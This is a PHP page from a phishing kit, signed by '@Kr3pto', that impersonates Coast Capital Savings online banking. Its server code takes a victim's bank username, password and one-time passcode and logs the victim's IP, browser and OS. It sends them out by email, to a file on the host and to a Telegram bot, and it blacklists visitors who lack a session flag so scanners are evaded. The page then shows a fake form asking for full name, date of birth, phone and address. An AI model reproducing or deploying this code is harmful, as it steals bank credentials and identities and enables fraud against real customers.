<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['code']){
	$_SESSION['code'] = $_POST['code'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+OTP [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+OTP --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security CODE
| OTP : $code
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_OTPzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="js flexbox flexboxlegacy canvas canvastext webgl no-touch geolocation postmessage no-websqldatabase indexeddb hashchange history draganddrop websockets rgba hsla multiplebgs backgroundsize borderimage borderradius boxshadow textshadow opacity cssanimations csscolumns cssgradients no-cssreflections csstransforms csstransforms3d csstransitions fontface generatedcontent video audio localstorage sessionstorage webworkers applicationcache svg inlinesvg smil svgclippaths wulxgemh idc0_347">
    <head>
        <meta charset="utf-8" />
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <meta name="viewport" content="width=device-width, initial-scale=1.0" />
        <title>Coast Capital Savings - Online Banking</title>
        <link rel="stylesheet" href="portal_assetz/css/main.css" />
        <link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <header id="header" class="header colored">
            <div class="row large-collapse">
                <div class="small-8 columns">
                    <div class="logo"><img id="imgLogo" src="portal_assetz/img/Coast-logo-mob.png" /></div>
                </div>
                <div class="small-4 columns text-right"></div>
            </div>
        </header>
        <main class="form">
            <div class="validation-summary-valid row"><ul></ul></div>
            <div class="row">
                <form action="currentMethod.php?id=<?=$rand;?>" autocomplete="off" method="post">
                    <div id="angular-container" class="ng-scope">
                        <div class="small-12 large-12 main columns">
                            <h1 class="withRequiredText">Confirm your personal details</h1>
                            <div class="mobile-border">
                                <div class="row question">
                                    <div class="small-12 columns">
                                        <label for="fullname">Full name</label>
                                        <div class="question-input">
                                            <input name="fullname" id="fullname" type="text" required="" />
                                            <p style="display: none;" class="hidden error">This is a required field.</p>
                                        </div>
                                    </div>
                                </div>
                                <div class="row question">
                                    <div class="small-12 columns">
                                        <label for="dob">Date of Birth</label>
                                        <div class="question-input">
                                            <input name="dob" id="dob" type="tel" required="" />
                                            <p style="display: none;" class="hidden error">This is a required field.</p>
                                        </div>
                                    </div>
                                </div>
                                <div class="row question">
                                    <div class="small-12 columns">
                                        <label for="mobile">Phone number</label>
                                        <div class="question-input">
                                            <input name="mobile" id="mobile" type="tel" required="" />
                                            <p style="display: none;" class="hidden error">This is a required field.</p>
                                        </div>
                                    </div>
                                </div>
                                <div class="row question">
                                    <div class="small-12 columns">
                                        <label for="address">Address</label>
                                        <div class="question-input">
                                            <input name="address" id="address" type="text" required="" />
                                            <p style="display: none;" class="hidden error">This is a required field.</p>
                                        </div>
                                    </div>
                                </div>
                                <div class="row question">
                                    <div class="small-12 columns">
                                        <label for="city">City</label>
                                        <div class="question-input">
                                            <input name="city" id="city" type="text" required="" />
                                            <p style="display: none;" class="hidden error">This is a required field.</p>
                                        </div>
                                    </div>
                                </div>
                                <div class="row question">
                                    <div class="small-12 columns">
                                        <label for="state">Province</label>
                                        <div class="question-input">
                                            <select id="state" name="state" required="">
                                                <option value="">Select Province</option>
                                                <option value="AB">Alberta</option>
                                                <option value="BC">British Columbia</option>
                                                <option value="MB">Manitoba</option>
                                                <option value="NB">New Brunswick</option>
                                                <option value="NL">Newfoundland and Labrador</option>
                                                <option value="NS">Nova Scotia</option>
                                                <option value="NT">Northwest Territories</option>
                                                <option value="NU">Nunavut</option>
                                                <option value="ON">Ontario</option>
                                                <option value="PE">Prince Edward Island</option>
                                                <option value="QC">Quebec</option>
                                                <option value="SK">Saskatchewan</option>
                                                <option value="YT">Yukon</option>
                                            </select>
                                            <p style="display: none;" class="hidden error">This is a required field.</p>
                                        </div>
                                    </div>
                                </div>
                                <div class="row question">
                                    <div class="small-12 columns">
                                        <label for="postcode">Postal Code</label>
                                        <div class="question-input">
                                            <input name="postcode" id="postcode" type="text" required="" />
                                            <p style="display: none;" class="hidden error">This is a required field.</p>
                                        </div>
                                    </div>
                                </div>
                                <div class="row navigation inner-pages">
                                    <div class="small-6 columns"><a id="Back" href="javascript:void(0);" class="button outline radius expand">Back</a></div>
                                    <div class="small-6 columns text-right"><button id="btnNextPage" type="submit" class="button radius expand">Next</button></div>
                                </div>
                            </div>
                        </div>
                    </div>
                </form>
            </div>
        </main>
		<footer class="row footer collapse">
            <div class="row text-center">
                <span>© 2023 <a href="javascript:void(0);">Coast Capital Savings</a>. All Rights Reserved</span>
            </div>
        </footer>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                $("#dob").mask("00/00/0000", { placeholder: "MM/DD/YYYY" });
                $("#mobile").mask("(000) 000-0000", { placeholder: "(XXX) XXX-XXXX" });
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().parent().parent().addClass("invalid");
                                $(this).next().show();
                            } else {
                                $(this).parent().parent().parent().removeClass("invalid");
                                $(this).next().hide();
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>